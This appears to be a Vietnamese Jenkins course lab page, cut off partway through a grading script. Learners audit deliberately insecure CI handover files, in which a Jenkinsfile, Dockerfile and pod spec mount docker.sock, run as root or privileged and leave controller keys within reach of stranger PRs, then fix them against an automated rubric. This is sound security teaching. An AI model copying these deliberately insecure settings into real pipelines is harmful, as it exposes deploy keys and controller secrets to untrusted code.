  <span class="lc-ico">📐</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Pipeline Syntax</span><span class="lc-sub">agent, reuseNode, when, beforeAgent and the dockerfile agent options.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/pipeline/docker/" target="_blank" rel="noopener">
  <span class="lc-ico">🐳</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Using Docker with Pipeline</span><span class="lc-sub">How Pipeline runs steps inside containers.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/doc/book/security/controller-isolation/" target="_blank" rel="noopener">
  <span class="lc-ico">🛡</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Controller Isolation</span><span class="lc-sub">Why builds must stay off the built-in node.</span></span>
</a>
<a class="link-card" href="https://plugins.jenkins.io/kubernetes/" target="_blank" rel="noopener">
  <span class="lc-ico">☸</span>
  <span class="lc-body"><span class="lc-title">Jenkins — Kubernetes plugin</span><span class="lc-sub">Pod templates, containers and their options.</span></span>
</a>
<a class="link-card" href="https://docs.docker.com/engine/security/" target="_blank" rel="noopener">
  <span class="lc-ico">🔑</span>
  <span class="lc-body"><span class="lc-title">Docker — Engine security</span><span class="lc-sub">Why control of the daemon is a very large power.</span></span>
</a>
<a class="link-card" href="https://github.com/advisories/GHSA-mrrh-fwg8-r2c3" target="_blank" rel="noopener">
  <span class="lc-ico">🔓</span>
  <span class="lc-body"><span class="lc-title">GitHub Advisory — tj-actions/changed-files</span><span class="lc-sub">The official advisory for CVE-2025-30066.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 3 · Bài 3.4 · Lab và Mốc dự án 3</span>
<h2>Một đội agent chạy xanh vẫn có thể đưa mã người lạ lên controller: hãy xếp lại từng build vào đúng máy</h2>
<p class="lead">Lab này gom cả chương 3 vào một việc thật: nhận cấu hình build LabFlow người khác để lại, nhìn tận mắt mỗi stage rơi vào máy nào và với tới khoá gì, sửa lại, rồi chấm bằng chương trình. Học xong bạn có một agent Docker dùng được cho đề tài của mình và giải thích được vì sao mỗi loại build nằm ở một chỗ riêng.</p>
<p>Cần có trước: lab dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-0-1-lab">bài 0.1</a> (thư mục <code>jgc-lab</code> có <code>labflow/</code>), Node 22.18 trở lên, Git, curl, shellcheck (công cụ soát script shell). Phần làm tại máy không cần Docker hay Jenkins. Phần đưa lên Jenkins thật cần daemon Docker riêng cho agent (daemon là dịch vụ chạy nền của Docker) đã dựng ở <a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">bài 3.1</a>. Windows: làm trong WSL (Linux chạy bên trong Windows).</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/github-actions/learn?lessonSlug=ga-13-3-bao-mat-self-hosted">GitHub Actions 13.3 — bảo mật runner tự host</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-13-4-mo-rong">13.4 — mở rộng runner</a>: PR (pull request, đề nghị gộp mã) chạy chính mã nằm trong nó, máy sống lâu giữ lại đồ của job trước, và máy build có thể được tạo theo nhu cầu rồi bỏ. Lab này không dạy lại các ý đó. Nó làm việc với những thứ riêng của Jenkins ở chương 3: <code>agent</code>, label, executor, <code>args</code>, pod template và mục Trust.</p></div>

<h3>Bối cảnh: "build vẫn xanh mà, đụng vào làm gì"</h3>
<p>Tình huống giả định. Tuần đầu OJT (thực tập tại doanh nghiệp), mentor nói: "Khách sắp cho một đối tác ngoài gửi PR vào repo LabFlow. Em rà phần máy build giúp anh trước". Bạn nhận bốn tệp. Người viết đã chuyển dự án và để lại một câu: "Chạy Docker hết rồi, sạch lắm".</p>
<p>Hãy nghĩ như người nhận bàn giao chìa khoá một xưởng. Câu "cửa nào cũng có khoá" chưa đủ. Bạn phải cầm từng chùm chìa đi thử: người thợ thuê ngoài mở được những phòng nào? Ở đây "chìa" là label và quyền Docker, "phòng" là các máy, "đồ quý" là khoá deploy (đưa bản mới lên máy chủ) và dữ liệu của controller (máy điều phối của Jenkins).</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Dựng bản bàn giao</span><span class="lz-d">Một script chép mã LabFlow và chạy thử trong "phòng sạch".</span></div><div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Vẽ bản đồ máy</span><span class="lz-d">Chương trình chỉ ra stage nào rơi vào đâu, với tới khoá gì.</span></div><div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa bốn tệp và chấm</span><span class="lz-d">Bộ chấm 10 điểm chạy trên máy bạn.</span></div><div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Đưa lên Jenkins thật</span><span class="lz-d">Chạy agent từ Dockerfile trên nhánh riêng.</span></div></div>

<h3>Bản đồ chương 3: ba câu hỏi để rà một đội máy</h3>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">3.1</span><div class="lz-nbody"><div class="lz-ntitle">Build chạy trong cái gì, giữ lại cái gì?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-1-docker-agent">agent { docker } và dockerfile</a>: ảnh ghim phiên bản, cờ <code>args</code>, volume cache, quyền uid, <code>docker.sock</code>.</div></div></div><div class="lz-node"><span class="lz-badge">3.2</span><div class="lz-nbody"><div class="lz-ntitle">Nếu máy là pod thì đơn đặt hàng viết gì?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-2-k8s-agent">Pod template</a>: container, tài nguyên, user, token.</div></div></div><div class="lz-node"><span class="lz-badge">3.3</span><div class="lz-nbody"><div class="lz-ntitle">Mã của ai được tới máy nào?</div><div class="lz-nsub"><a href="/courses/jenkins-gitlab-ci/learn?lessonSlug=jgc-3-3-bao-mat-agent">Bảo mật agent</a>: controller 0 executor, Trust, máy dùng một lần, chiều mạng ra.</div></div></div></div>
<p>Bốn chữ lặp lại suốt lab. <strong>Agent</strong> là máy làm việc mà Jenkins gửi lệnh tới. <strong>Executor</strong> là một "chỗ ngồi" trên máy, mỗi chỗ chạy một việc. <strong>Label</strong> (nhãn) dùng để chọn máy. <strong>Volume</strong> là ổ chứa do Docker quản, còn lại sau khi container bị xoá.</p>

<h3>Đề bài và yêu cầu</h3>
<p>Sửa bốn tệp trong <code>ban-giao/</code>: <code>Jenkinsfile</code>, <code>ci-agent/Dockerfile</code>, <code>doi-agent.yaml</code> và <code>ci/pod.yaml</code>. <strong>Không</strong> sửa <code>src/</code>, <code>test/</code> hay script trong <code>ci/</code> để cho qua. Không xoá khoá <code>deploy_key</code> khỏi đội máy: nó phải nằm đâu đó thì mới deploy được.</p>
<ol>
<li>PR của người lạ từ fork (bản sao repo của người ngoài) không được tự chọn máy, không với tới khoá nào, không chạy trên controller.</li>
<li><code>built-in</code> (chính máy controller khi đóng vai nơi chạy build) có 0 executor.</li>
<li>Nhánh <code>main</code> chạy hết không treo. Chỉ stage deploy, ở máy mang label <code>deploy</code>, được thấy khoá. PR không deploy.</li>
<li>Mọi ảnh dùng để build được ghim phiên bản.</li>
<li><code>args</code> không có <code>docker.sock</code> (cửa ra lệnh cho Docker), không <code>--privileged</code> (chế độ đặc quyền), không chạy root, không dùng mạng của máy chủ.</li>
<li>Mã chưa gộp chạy trên máy dùng một lần và không chung volume cache với build của <code>main</code>.</li>
<li>Smoke test (kiểm khói: gọi vài đường dẫn cốt lõi) chạy trong ảnh dựng từ <code>ci-agent/Dockerfile</code>, có <code>curl</code>; thư mục <code>/npm-cache</code> thuộc uid (số định danh người dùng) 1000. Bộ chấm nhận hai cách có <code>curl</code>: cài bằng <code>apt-get install</code> (viết nhiều dòng nối bằng <code>&#92;</code> cũng được), hoặc dùng ảnh node đầy đủ như <code>node:22-bookworm</code> đã có sẵn. Quyền thư mục phải đặt bằng <code>chown</code>, ví dụ <code>chown 1000:1000 /npm-cache</code> hoặc <code>chown -R node:node /npm-cache</code> (<code>node</code> là tên của uid 1000 trong ảnh node).</li>
<li><code>ci/pod.yaml</code>, mô tả pod (nhóm container chạy cùng nhau) dùng khi chạy trên Kubernetes: tắt gắn token, không root, không privileged hay hostPath (gắn thẳng ổ đĩa của máy trong cụm), ảnh ghim.</li>
<li>Trong pod đó, mỗi container khai trong tệp (kể cả <code>jnlp</code>) có request CPU, request RAM (request: phần xin giữ trước) và limit RAM (trần). Container công cụ nằm chờ được, không ghi đè lệnh của container <code>jnlp</code> (container chạy phần mềm agent).</li>
</ol>

<h3>Mã khởi đầu: dựng thư mục bàn giao</h3>
<p>Tạo thư mục <code>jgc-lab/b34</code> (cạnh <code>jgc-lab/labflow</code>), rồi trong đó chạy <code>npm install js-yaml@4</code> (thư viện đọc YAML). Mọi tệp dưới đây nằm trong <code>b34</code>. Tệp đầu là <code>doc-jf.mjs</code> của bài 2.1, đọc Jenkinsfile thành cây theo dấu ngoặc:</p>
<pre><code class="language-javascript">// Đọc Jenkinsfile thành cây theo dấu { }. KHÔNG hiểu Groovy: chỉ đủ cho khung declarative.
const MANH = /'''[&#92;s&#92;S]*?'''|'(?:&#92;&#92;.|[^'&#92;&#92;&#92;n])*'|"(?:&#92;&#92;.|[^"&#92;&#92;&#92;n])*"|&#92;/&#92;/[^&#92;n]*|&#92;/&#92;*[&#92;s&#92;S]*?&#92;*&#92;/|[&#92;s&#92;S]/g;

export function docCay(chu) {
  const goc = { head: '', dong: 0, con: [], chamPhay: [] };
  const chong = [goc];
  let dem = '', dongDau = 1, dong = 1, ngoac = 0;
  const chot = () =&gt; {
    if (dem.trim()) chong.at(-1).con.push({ head: dem.trim(), dong: dongDau, con: null });
    dem = '';
  };
  for (const [m] of chu.matchAll(MANH)) {
    if (m.startsWith('//') || m.startsWith('/*')) { /* bỏ chú thích */ }
    else if (m === '{') {
      const nut = { head: dem.trim(), dong: dem.trim() ? dongDau : dong, con: [] };
      chong.at(-1).con.push(nut);
      chong.push(nut);
      dem = '';
    } else if (m === '}') { chot(); chong.pop(); }
    else if (m === '&#92;n' &amp;&amp; ngoac === 0) chot();
    else {
      if (m === ';' &amp;&amp; ngoac === 0) goc.chamPhay.push(dong);
      if (m === '(') ngoac++;
      if (m === ')') ngoac--;
      if (!dem.trim()) dongDau = dong;
      dem += m;
    }
    dong += m.split('&#92;n').length - 1;
  }
  chot();
  if (chong.length !== 1) throw new Error('thiếu hoặc thừa dấu { }');
  return goc;
}

export const ten = (nut) =&gt; nut.head.split(/[&#92;s(]/)[0];
export const tim = (nut, t) =&gt; nut?.con?.find((c) =&gt; ten(c) === t);
export const tenStage = (nut) =&gt; nut.head.match(/&#92;(&#92;s*['"](.*)['"]&#92;s*&#92;)/)?.[1];</code></pre>
<p>Tệp <code>00-dung.sh</code> chép mã LabFlow vào <code>ban-giao/</code>, viết thêm hai script, rồi chạy test và smoke trong một "phòng sạch": thư mục HOME rỗng, không thừa hưởng biến môi trường nào của máy bạn ngoài <code>PATH</code> (danh sách thư mục để tìm lệnh). Mục đích là chứng minh một điều trước khi bàn bảo mật: <strong>bước test của LabFlow không cần bí mật nào</strong>.</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# Dùng: ./00-dung.sh [thư-mục-labflow]. Tạo ban-giao/ từ mã LabFlow, rồi chạy thử trong "phòng sạch".
set -euo pipefail
cd "$(dirname "$0")"
nguon="$(cd "&#36;{1:-../labflow}" &amp;&amp; pwd)"
rm -rf ban-giao
mkdir -p ban-giao/ci ban-giao/ci-agent
cp -R "$nguon/package.json" "$nguon/src" "$nguon/test" ban-giao/
cp "$nguon/ci/test.sh" "$nguon/ci/smoke.sh" ban-giao/ci/

cat &gt; ban-giao/ci/dong-goi.sh &lt;&lt;'HET'
#!/usr/bin/env bash
set -euo pipefail
cd "$(dirname "$0")/.."
rm -rf dist
mkdir -p dist
tar -czf "dist/labflow-&#36;{BUILD_NUMBER:-local}.tgz" package.json src
echo "da dong goi"
HET

cat &gt; ban-giao/ci/deploy-gia.sh &lt;&lt;'HET'
#!/usr/bin/env bash
# Deploy GIA: chi in viec se lam.
set -euo pipefail
echo "DEPLOY GIA labflow -&gt; &#36;{DICH:?chua dat DICH}"
HET

chmod +x ban-giao/ci/*.sh
(cd ban-giao &amp;&amp; npm install --package-lock-only --offline --no-audit --no-fund &gt; /dev/null)

# Phong sach: HOME rong, ngoai PATH khong thua huong bien moi truong nao cua may ban
sach="$(mktemp -d)"
trap 'rm -rf "$sach"' EXIT
mkdir "$sach/home"
cp -R ban-giao "$sach/ws"
# shellcheck disable=SC2016
env -i PATH="$PATH" HOME="$sach/home" PORT=20433 bash -c '
  set -euo pipefail
  cd "$1"
  npm ci --offline --no-audit --no-fund &gt; /dev/null
  ./ci/test.sh
  ./ci/smoke.sh
' _ "$sach/ws"
echo "--- build de lai gi trong HOME vua rong:"
ls -A "$sach/home"</code></pre>
<p>Chạy <code>chmod +x 00-dung.sh &amp;&amp; ./00-dung.sh</code> (dùng cổng 20433 trên <code>127.0.0.1</code>). Output trên máy soạn (macOS arm64, Node 26.8.1):</p>
<div class="out">== test LabFlow @ local ==
..
== xong ==
curl: (7) Failed to connect to 127.0.0.1 port 20433 after 0 ms: Couldn't connect to server
200 /health
200 /api/phong
200 /api/trung?phong=A1&amp;tu=8&amp;den=10
SMOKE OK
--- build de lai gi trong HOME vua rong:
.npm</div>
<p>Dòng <code>curl: (7)</code> là lần gọi đầu, khi server chưa kịp nghe; <code>curl</code> thử lại và qua. Máy bạn có thể không thấy dòng đó. Hai dòng cuối đáng nhớ: HOME lúc đầu rỗng, sau một lần build đã có <code>.npm</code>. Build nào cũng để lại dấu vết.</p>
<p>Giờ lưu bốn tệp "người cũ để lại" vào <code>ban-giao/</code>. <strong>Chạy lại <code>00-dung.sh</code> sẽ xoá cả <code>ban-giao/</code></strong>, nên bản bạn sửa dở hãy chép ra ngoài trước. Tệp thứ nhất, <code>ban-giao/Jenkinsfile</code>:</p>
<pre><code class="language-text">pipeline {
  agent { label 'linux' }
  options {
    timeout(time: 15, unit: 'MINUTES')
    disableConcurrentBuilds()
  }
  environment {
    npm_config_cache = '/npm-cache'
  }
  stages {
    stage('Test') {
      agent {
        docker {
          image 'node'
          args '-u root -v /var/run/docker.sock:/var/run/docker.sock -v labflow-npm:/npm-cache'
        }
      }
      steps {
        sh 'npm ci'
        sh './ci/test.sh'
      }
    }
    stage('Smoke') {
      agent {
        docker {
          image 'node:22-bookworm'
        }
      }
      steps {
        sh './ci/smoke.sh'
      }
    }
    stage('Dong goi') {
      steps {
        sh './ci/dong-goi.sh'
      }
    }
    stage('Deploy staging') {
      when {
        branch 'main'
      }
      environment {
        DICH = 'staging'
      }
      steps {
        sh './ci/deploy-gia.sh'
      }
    }
  }
}</code></pre>
<p>Tệp <code>ban-giao/ci-agent/Dockerfile</code> (người cũ viết rồi không ai dùng):</p>
<pre><code class="language-text">FROM node:latest
RUN npm install -g npm</code></pre>
<p>Tệp <code>ban-giao/doi-agent.yaml</code>. Đây là "hồ sơ đội máy" theo định dạng tự đặt cho lab, <strong>không phải</strong> tệp cấu hình Jenkins. <code>trust</code> là mức tin cậy PR từ fork, <code>ephemeral</code> là máy dùng một lần, <code>secrets</code> là tên các thứ quý nằm trên máy. Người cũ đã cài Docker thẳng lên máy controller "cho tiện":</p>
<pre><code class="language-yaml"># Hồ sơ đội máy của lab. Định dạng TỰ ĐẶT cho bài này, KHÔNG phải JCasC.
trust: Everyone
nodes:
  - name: agent1
    executors: 1
    labels: [linux]
    docker: true
    ephemeral: false
    secrets: [deploy_key]
  - name: built-in
    executors: 2
    labels: [built-in]
    docker: true
    ephemeral: false
    secrets: [master.key, credentials.xml]</code></pre>
<p>Tệp <code>ban-giao/ci/pod.yaml</code>:</p>
<pre><code class="language-yaml">apiVersion: v1
kind: Pod
spec:
  containers:
    - name: node
      image: node
      command: ["sleep"]
      args: ["99d"]
      securityContext:
        privileged: true
      volumeMounts:
        - { name: sock, mountPath: /var/run/docker.sock }
  volumes:
    - name: sock
      hostPath: { path: /var/run/docker.sock }</code></pre>
<p>(Bốn tệp này không chạy trên Jenkins, Docker hay cụm thật trong bài — máy soạn không dùng các công cụ đó. Hành vi được mô phỏng ở mục sau.) Trước khi chạy gì, đọc từ trên xuống và ghi ra giấy mọi chỗ bạn nghi.</p>

<h3>Nhìn tận mắt: bản đồ "stage nào rơi vào máy nào"</h3>
<p>Tệp <code>01-ban-do.mjs</code> đọc <em>chính</em> Jenkinsfile và hồ sơ đội máy của bạn, rồi cấp executor cho từng stage (chặng của pipeline) theo thứ tự.</p>
<table><thead><tr><th>Giữ đúng quy tắc</th><th>Bỏ qua</th></tr></thead><tbody>
<tr><td>Agent ở đầu pipeline giữ một executor suốt; stage có agent riêng (không <code>reuseNode</code>, tức không dùng lại chỗ đã có) xin thêm một executor</td><td>Hàng đợi nhiều build, ô "Docker label", cách Jenkins thật chọn giữa nhiều máy cùng rảnh (ở đây lấy máy đứng trước trong tệp)</td></tr>
<tr><td>Label chọn máy còn executor trống; <code>when</code> với <code>branch</code>, <code>changeRequest</code>, <code>not</code></td><td>Groovy, plugin, checkout mã, <code>stash</code></td></tr>
<tr><td>Chạy thẳng trên máy, hoặc container có <code>docker.sock</code> hay privileged, thì coi là với tới khoá của máy</td><td>Lỗ hổng container, biến môi trường, đường mạng. Container không có hai cờ đó được coi là không thấy tệp của máy</td></tr>
<tr><td>Chỉ mức <code>Everyone</code> cho PR của người lạ dùng Jenkinsfile của chính nó</td><td>Các mức Trust ở giữa chỉ xét cho "người lạ"</td></tr>
</tbody></table>
<pre><code class="language-javascript">// Bản đồ "stage nào rơi vào máy nào, ở đó với tới được gì". Đọc Jenkinsfile và doi-agent.yaml của bạn.
// Dùng: node 01-ban-do.mjs ban-giao
import fs from 'node:fs';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import yaml from 'js-yaml';
import { docCay, ten, tim, tenStage } from './doc-jf.mjs';

const chu = (cau) =&gt; cau?.match(/'([^']*)'/)?.[1];

function docAgent(nut) {
  if (!nut || nut.head === 'agent none') return null;
  if (nut.head === 'agent any') return { loai: 'may', args: '' };
  const trong = tim(nut, 'docker') ?? tim(nut, 'dockerfile');
  const noi = trong ?? nut;
  const lay = (k) =&gt; chu(tim(noi, k)?.head);
  return {
    loai: trong ? ten(trong) : 'may',
    label: lay('label'), image: lay('image'), dir: lay('dir'), args: lay('args') ?? '',
    dungLai: tim(noi, 'reuseNode')?.head.endsWith('true') ?? false,
  };
}

// when: chỉ hiểu branch, changeRequest, not
function dung(nut, nhanh) {
  const t = ten(nut);
  if (t === 'when') return nut.con.filter((c) =&gt; ten(c) !== 'beforeAgent').every((c) =&gt; dung(c, nhanh));
  if (t === 'not') return !nut.con.every((c) =&gt; dung(c, nhanh));
  if (t === 'branch') return nhanh === chu(nut.head);
  if (t === 'changeRequest') return nhanh.startsWith('PR-');
  throw new Error(&#96;mô phỏng không hiểu điều kiện: &#36;{t}&#96;);
}

export function docThuMuc(thuMuc) {
  const doc = (f) =&gt; fs.readFileSync(path.join(thuMuc, f), 'utf8');
  return { thuMuc, doc, p: tim(docCay(doc('Jenkinsfile')), 'pipeline'), doi: yaml.load(doc('doi-agent.yaml')) };
}

export function chay({ p, doi }, nhanh) {
  const ban = {}; // executor đang bị giữ trên từng node
  const xin = (label) =&gt; {
    const n = doi.nodes.find((x) =&gt; x.executors &gt; (ban[x.name] ?? 0) &amp;&amp; (!label || x.labels.includes(label)));
    if (n) ban[n.name] = (ban[n.name] ?? 0) + 1;
    return n;
  };
  const kq = { stages: [], hong: null };
  const goc = docAgent(tim(p, 'agent'));
  const nodeGoc = goc &amp;&amp; xin(goc.label);
  if (goc &amp;&amp; !nodeGoc) return { ...kq, hong: 'TREO: không node nào nhận được pipeline' };
  for (const s of tim(p, 'stages').con) {
    const khiNao = tim(s, 'when');
    if (khiNao &amp;&amp; !dung(khiNao, nhanh)) continue;
    const rieng = docAgent(tim(s, 'agent'));
    const a = rieng ?? goc;
    const xinThem = rieng &amp;&amp; !rieng.dungLai;
    const node = xinThem ? xin(rieng.label) : nodeGoc;
    if (!node) { kq.hong = &#96;TREO ở stage "&#36;{tenStage(s)}": không còn executor trống phù hợp&#96;; break; }
    const hop = a.loai !== 'may';
    if (hop &amp;&amp; !node.docker) { kq.hong = &#96;ĐỎ ở stage "&#36;{tenStage(s)}": &#36;{node.name} không có Docker&#96;; break; }
    const moCua = /docker&#92;.sock|--privileged/.test(a.args);
    kq.stages.push({
      ten: tenStage(s), node, a, moCua,
      lenh: tim(s, 'steps').con.map((c) =&gt; c.head).join('&#92;n'),
      voiToi: !hop || moCua ? node.secrets : [],
      volume: [...a.args.matchAll(/-v ([a-z][&#92;w.-]*):/g)].map((m) =&gt; m[1]),
    });
    if (xinThem) ban[node.name] -= 1; // stage xong thì trả executor
  }
  return kq;
}

export const duocDungJenkinsfileRieng = (trust) =&gt; trust === 'Everyone';

function in1(ct, tieuDe, nhanh) {
  console.log(&#96;&#92;n== &#36;{tieuDe}&#96;);
  const kq = chay(ct, nhanh);
  for (const s of kq.stages) {
    const o = s.a.loai === 'may' ? 'thẳng trên máy' : &#96;trong container&#36;{s.moCua ? ' CÓ CỬA RA MÁY' : ''}&#96;;
    console.log(&#96;   &#36;{s.ten} -&gt; &#36;{s.node.name} (&#36;{o})&#96;);
    console.log(&#96;      khoá với tới: &#36;{s.voiToi.join(', ') || 'không'}&#36;{s.volume.length ? &#96; | volume: &#36;{s.volume.join(', ')}&#96; : ''}&#96;);
  }
  if (kq.hong) console.log(&#96;   &#36;{kq.hong}&#96;);
}

const tuChon = (ct) =&gt; ct.doi.nodes.filter((n) =&gt; n.executors &gt; 0)
  .map((n) =&gt; &#96;&#36;{n.name}[&#36;{n.secrets.join(', ') || 'không khoá'}]&#96;).join(' ');

if (import.meta.url === pathToFileURL(process.argv[1]).href) {
  console.log('MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/');
  const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
  in1(ct, 'push main', 'main');
  in1(ct, 'PR-7 của người lạ, không sửa Jenkinsfile', 'PR-7');
  console.log('&#92;n== PR của người lạ có sửa Jenkinsfile');
  console.log(duocDungJenkinsfileRieng(ct.doi.trust)
    ? &#96;   tự chọn được máy: &#36;{tuChon(ct)}&#96;
    : '   bản sửa bị bỏ qua: dùng Jenkinsfile của nhánh đích (script trong ci/ vẫn là của PR)');
  console.log('&#92;n== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile');
  console.log(&#96;   tự chọn được máy: &#36;{tuChon(ct)}&#96;);
}</code></pre>
<p>Chạy <code>node 01-ban-do.mjs ban-giao</code>:</p>
<div class="out">MÔ PHỎNG (không phải Jenkins thật) — luật executor/label theo jenkins.io/doc/book/pipeline/syntax/

== push main
   Test -&gt; built-in (trong container CÓ CỬA RA MÁY)
      khoá với tới: master.key, credentials.xml | volume: labflow-npm
   Smoke -&gt; built-in (trong container)
      khoá với tới: không
   Dong goi -&gt; agent1 (thẳng trên máy)
      khoá với tới: deploy_key
   Deploy staging -&gt; agent1 (thẳng trên máy)
      khoá với tới: deploy_key

== PR-7 của người lạ, không sửa Jenkinsfile
   Test -&gt; built-in (trong container CÓ CỬA RA MÁY)
      khoá với tới: master.key, credentials.xml | volume: labflow-npm
   Smoke -&gt; built-in (trong container)
      khoá với tới: không
   Dong goi -&gt; agent1 (thẳng trên máy)
      khoá với tới: deploy_key

== PR của người lạ có sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key] built-in[master.key, credentials.xml]

== người đẩy được nhánh vào repo (hoặc tài khoản đó bị chiếm) sửa Jenkinsfile
   tự chọn được máy: agent1[deploy_key] built-in[master.key, credentials.xml]</div>
<p>Đọc từng điều, chậm thôi.</p>
<ul>
<li><strong>Test chạy trên controller.</strong> Pipeline giữ chỗ duy nhất của <code>agent1</code>. Stage Test xin thêm một chỗ, và máy còn trống là <code>built-in</code>. Ở đó nó chạy bằng root với <code>docker.sock</code>, nên với tới <code>master.key</code> và <code>credentials.xml</code>.</li>
<li><strong>PR của người lạ đi đúng con đường đó.</strong> Stage Deploy bị <code>when</code> bỏ, nhưng stage <code>Dong goi</code> vẫn chạy <code>ci/dong-goi.sh</code> <em>của PR</em> ngay trên máy giữ <code>deploy_key</code>. Không cần deploy mới lấy được khoá deploy.</li>
<li><strong>Một volume cho mọi người.</strong> <code>labflow-npm</code> được cả PR lẫn <code>main</code> ghi vào.</li>
<li><strong>Người lạ tự chọn máy.</strong> <code>trust: Everyone</code> cho PR dùng Jenkinsfile của nó.</li>
</ul>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">1</span><span class="lz-t">Người lạ mở PR</span><span class="lz-d">Chỉ sửa một tệp test, không đụng Jenkinsfile.</span></div><div class="lz-step"><span class="lz-k">2</span><span class="lz-t">Pipeline giữ agent1</span><span class="lz-d">Chỗ duy nhất của máy đó đã hết.</span></div><div class="lz-step"><span class="lz-k">3</span><span class="lz-t">Test rơi lên controller</span><span class="lz-d">Container root, cầm docker.sock.</span></div><div class="lz-step"><span class="lz-k">4</span><span class="lz-t">Đọc được khoá</span><span class="lz-d">Mã trong test ra lệnh cho Docker của máy.</span></div></div>
<div class="pitfall co-tieu-de"><p><strong>Bẫy — "chạy trong Docker hết rồi nên sạch".</strong> Container chỉ cho bộ công cụ mới. Nó không quyết định <em>máy nào</em> được chọn, và <code>docker.sock</code> trong <code>args</code> mở đường ra khỏi container. Cách tránh: với mỗi stage, trả lời đủ ba câu: máy nào, cờ gì, trên máy đó có gì đáng lấy.</p></div>

<h3>Rubric: bộ chấm 10 điểm</h3>
<p>Rubric (bảng tiêu chí chấm điểm) ở đây là một chương trình, nên bạn không tự chấm nương tay được.</p>
<table><thead><tr><th>#</th><th>Tiêu chí</th><th>Điểm</th><th>Bộ chấm kiểm bằng cách</th><th>Ôn ở</th></tr></thead><tbody>
<tr><td>1</td><td>PR người lạ không chọn máy, không khoá, không lên controller</td><td>2</td><td>Mô phỏng PR-7</td><td>3.3</td></tr>
<tr><td>2</td><td><code>built-in</code> 0 executor</td><td>1</td><td>Đọc <code>doi-agent.yaml</code></td><td>3.3</td></tr>
<tr><td>3</td><td><code>main</code> chạy hết, khoá chỉ ở stage deploy</td><td>1</td><td>Mô phỏng <code>main</code> và PR-7</td><td>3.1, 3.3</td></tr>
<tr><td>4</td><td>Ảnh ghim phiên bản</td><td>1</td><td><code>image</code> hoặc dòng <code>FROM</code></td><td>3.1</td></tr>
<tr><td>5</td><td><code>args</code> sạch</td><td>1</td><td>Dò chữ</td><td>3.1</td></tr>
<tr><td>6</td><td>Máy dùng một lần, volume tách</td><td>1</td><td>So hai lượt mô phỏng</td><td>3.1, 3.3</td></tr>
<tr><td>7</td><td>Ảnh CI đủ công cụ và quyền</td><td>1</td><td>Đọc Dockerfile được dùng, đã nối các dòng <code>&#92;</code></td><td>3.1</td></tr>
<tr><td>8</td><td>Pod an toàn</td><td>1</td><td>Đọc <code>ci/pod.yaml</code></td><td>3.2</td></tr>
<tr><td>9</td><td>Mọi container có request CPU, RAM và limit RAM; đúng vai container</td><td>1</td><td>Đọc <code>ci/pod.yaml</code></td><td>3.2</td></tr>
</tbody></table>
<p>Lưu thành <code>b34/02-cham.mjs</code>:</p>
<pre><code class="language-javascript">// Chấm lab 3 thang 10. Dùng: node 02-cham.mjs ban-giao
import yaml from 'js-yaml';
import { docThuMuc, chay, duocDungJenkinsfileRieng } from './01-ban-do.mjs';

const ct = docThuMuc(process.argv[2] ?? 'ban-giao');
const main = chay(ct, 'main');
const pr = chay(ct, 'PR-7');
const tatCa = [...main.stages, ...pr.stages];
const hopDung = tatCa.filter((s) =&gt; s.a.loai !== 'may');
const laDeploy = (s) =&gt; s.lenh.includes('deploy-gia');
const ghim = (anh) =&gt; /:[&#92;w.-]+(@sha256:&#92;w+)?$/.test(anh) &amp;&amp; !anh.endsWith(':latest');
// Dockerfile: bỏ dòng chú thích, nối các dòng kết thúc bằng &#92; rồi mới dò
const dockerfile = (s) =&gt; ct.doc(&#96;&#36;{s.a.dir ?? '.'}/Dockerfile&#96;)
  .replace(/^&#92;s*#.*$/gm, '').replace(/&#92;&#92;[ &#92;t]*&#92;r?&#92;n&#92;s*/g, ' ');
const cacAnhFrom = (d) =&gt; [...d.matchAll(/^FROM&#92;s+(?:--&#92;S+&#92;s+)*(&#92;S+)/gm)].map((m) =&gt; m[1]);
// curl: tự cài bằng apt-get, hoặc ảnh cuối là node bản đầy đủ (không -slim) đã có sẵn
const coCurl = (d) =&gt; /&#92;bapt(-get)?&#92;s+(-&#92;S+&#92;s+)*install&#92;b[^&#92;n;&amp;|]*(?&lt;![&#92;w-])curl(?![&#92;w-])/.test(d)
  || /^node:&#92;d[&#92;d.]*-(bookworm|trixie)(@sha256:&#92;w+)?$/.test(cacAnhFrom(d).at(-1) ?? '');
const chuCache = (d) =&gt; /&#92;bchown&#92;s+(-&#92;S+&#92;s+)*(1000|node)(:(1000|node))?&#92;s+&#92;/npm-cache(?![&#92;w-])/.test(d);
const anhGhim = (s) =&gt; (s.a.loai === 'docker'
  ? ghim(s.a.image)
  : cacAnhFrom(dockerfile(s)).every(ghim));
const pod = yaml.load(ct.doc('ci/pod.yaml')).spec;
const congCu = pod.containers.filter((c) =&gt; c.name !== 'jnlp');

const TIEU_CHI = [
  [2, 'PR người lạ: không tự chọn máy, không khoá, không chạy trên controller', () =&gt;
    !duocDungJenkinsfileRieng(ct.doi.trust) &amp;&amp; !pr.hong &amp;&amp; pr.stages.some((s) =&gt; s.lenh.includes('ci/test.sh'))
